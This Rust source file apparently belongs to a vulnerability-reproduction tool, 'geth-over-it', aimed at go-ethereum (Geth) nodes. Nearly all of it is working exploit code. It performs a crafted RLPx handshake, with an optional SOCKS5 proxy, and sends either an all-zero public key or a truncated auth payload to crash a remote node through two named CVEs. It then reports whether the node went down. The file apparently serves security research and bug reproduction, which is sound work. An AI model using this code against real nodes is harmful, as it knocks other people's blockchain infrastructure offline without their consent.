// SPDX-FileCopyrightText: 2026 Ledger SAS
//
// SPDX-License-Identifier: MIT

use std::{process::exit, time::Duration};

use clap::{Args, Parser, Subcommand};
use tokio::{io::AsyncWriteExt, net::TcpStream, time::timeout};
use tokio_socks::tcp::socks5::Socks5Stream;

mod crypto;
mod p2p_handshake;

use self::{
    crypto::{NodeId, derive_ecies_keys, new_simple_secret_key, secret2public, sha256_hmac},
    p2p_handshake::{AsyncReadWrite, RlpxError, receive_with_timeout},
};

#[derive(Parser)]
#[command(name = "geth-over-it")]
#[command(about = "Reproduce Geth (go-ethereum) vulnerabilities")]
struct Cli {
    /// Recipient node endpoint (e.g. 127.0.0.1:30303)
    #[arg(short, long, default_value = "127.0.0.1:30303", global = true)]
    endpoint: String,
    /// Remote Node ID (64 bytes in hexadecimal)
    #[arg(short, long, default_value = "", global = true)]
    node_id: String,
    /// Optional SOCKS5 proxy (e.g. to use 'ssh -D 1080' proxy)
    #[arg(long, global = true)]
    socks_proxy: Option<String>,
    #[command(subcommand)]
    command: Commands,
}

#[derive(Subcommand)]
enum Commands {
    /// Show RLPx handshake info (client version, protocol version, remote node ID)
    Info,
    /// Exploit Geth CVE-2025-24883: DoS by sending an all-zero public key
    Zeropub,
    /// Exploit Geth CVE-2026-22862: DoS by sending a truncated message
    Smallenc(SmallencArgs),
}

#[derive(Args)]
struct SmallencArgs {
    /// Payload to send, encoded in hexadecimal
    #[arg(short, long, default_value = "00")]
    payload: String,
}

#[tokio::main]
async fn main() {
    let cli = Cli::parse();
    if cli.node_id.is_empty() {
        eprintln!("Missing argument -n/--node-id");
        exit(1);
    }
    let node_id = NodeId::from_hex(&cli.node_id);

    // Connect to the endpoint here
    //let transport: Box<dyn AsyncRead + AsyncWrite>;
    let mut transport: Box<dyn AsyncReadWrite + Unpin>;
    if let Some(socks_proxy) = cli.socks_proxy {
        transport = match timeout(
            Duration::from_secs(3),
            Socks5Stream::connect(socks_proxy.as_str(), cli.endpoint.as_str()),
        )
        .await
        {
            Ok(Ok(t)) => Box::new(t),
            Ok(Err(err)) => {
                eprintln!(
                    "Failed to connect to {} through SOCK proxy {socks_proxy}: {err}",
                    cli.endpoint
                );
                exit(1);
            }
            Err(_) => {
                eprintln!(
                    "Timed out while trying to connect to {} through SOCK proxy {socks_proxy}",
                    cli.endpoint
                );
                exit(1);
            }
        };
    } else {
        transport = match timeout(Duration::from_secs(3), TcpStream::connect(&cli.endpoint)).await {
            Ok(Ok(t)) => Box::new(t),
            Ok(Err(err)) => {
                eprintln!("Failed to connect to {}: {err}", cli.endpoint);
                exit(1);
            }
            Err(_) => {
                eprintln!("Timed out while trying to connect to {}", cli.endpoint);
                exit(1);
            }
        };
    }

    let result = match cli.command {
        Commands::Info => run_info(&mut transport, &node_id).await,
        Commands::Zeropub => run_zeropub(&mut transport, &node_id).await,
        Commands::Smallenc(args) => run_smallenc(&mut transport, &node_id, &args.payload).await,
    };
    if let Err(err) = result {
        eprintln!("{err}");
        exit(1);
    }
}

async fn run_info(
    transport: &mut (dyn AsyncReadWrite + Unpin),
    node_id: &NodeId,
) -> Result<(), String> {
    let hello = self::p2p_handshake::perform_handshake_with_recipient(transport, node_id, false)
        .await
        .map_err(|err| format!("RLPx handshake failed with error: {err}"))?;
    println!("Protocol version: {}", hello.protocol_version);
    println!("Client version: {}", hello.client_version);
    println!("Capabilities: {:?}", hello.capabilities);
    println!("Port: {}", hello.port);
    println!("Node ID: {}", hello.node_id);
    Ok(())
}

async fn run_zeropub(
    transport: &mut (dyn AsyncReadWrite + Unpin),
    node_id: &NodeId,
) -> Result<(), String> {
    let result =
        self::p2p_handshake::perform_handshake_with_recipient(transport, node_id, true).await;
    match result {
        Ok(hello) => {
            return Err(format!("Received unexpected Hello message: {hello:?}"));
        }
        Err(RlpxError::RejectedAuth) => {
            println!("Remote node rejected the authentication message (not vulnerable?)")
        }
        Err(RlpxError::TcpRecvFailed(msg, io_err)) if msg == "frame header" => {
            println!("Crashed remote node (IO error {io_err})");
        }
        Err(err) => {
            return Err(format!("Received unknown error: {err}"));
        }
    }
    Ok(())
}

async fn run_smallenc(
    transport: &mut (dyn AsyncReadWrite + Unpin),
    node_id: &NodeId,
    payload_hex: &str,
) -> Result<(), String> {
    let fake_enc_auth_body: Vec<u8> =
        hex::decode(payload_hex).map_err(|err| format!("Invalid hex payload: {err}"))?;

    let remote_public_key = node_id.to_pubkey();
    let secret_key = new_simple_secret_key();
    let public_key_bytes = secret2public(&secret_key).serialize_uncompressed();
    let (_enc_key, mac_key) = derive_ecies_keys(&remote_public_key, &secret_key);

    let enc_auth_body_size: u16 = u16::try_from(65 + fake_enc_auth_body.len() + 32).unwrap();
    let tag = sha256_hmac(
        mac_key.as_ref(),
        &[&fake_enc_auth_body, &enc_auth_body_size.to_be_bytes()],
    );

    let buf = [
        &enc_auth_body_size.to_be_bytes(),
        &public_key_bytes[..],
        &fake_enc_auth_body,
        &tag[..],
    ]
    .concat();
    assert_eq!(buf.len(), 2 + (enc_auth_body_size as usize));

    transport
        .write_all(&buf)
        .await
        .map_err(|err| format!("Failed to send RLPx auth: {err}"))?;

    let mut buf = vec![0u8; 2];
    if let Err(err) = receive_with_timeout(transport, "auth ack size", &mut buf).await {
        if let RlpxError::TcpRecvFailed(_, io_err) = &err
            && io_err.kind() == std::io::ErrorKind::UnexpectedEof
        {
            // Both patched and vulnerable nodes stop the connection here
            println!("Remote node closed connection (crashed or not vulnerable)");
        } else {
            return Err(format!(
                "Received unknown error when receiving auth ack: {err}"
            ));
        }
    } else {
        return Err("Received unexpected auth ack message".to_string());
    }

    Ok(())
}
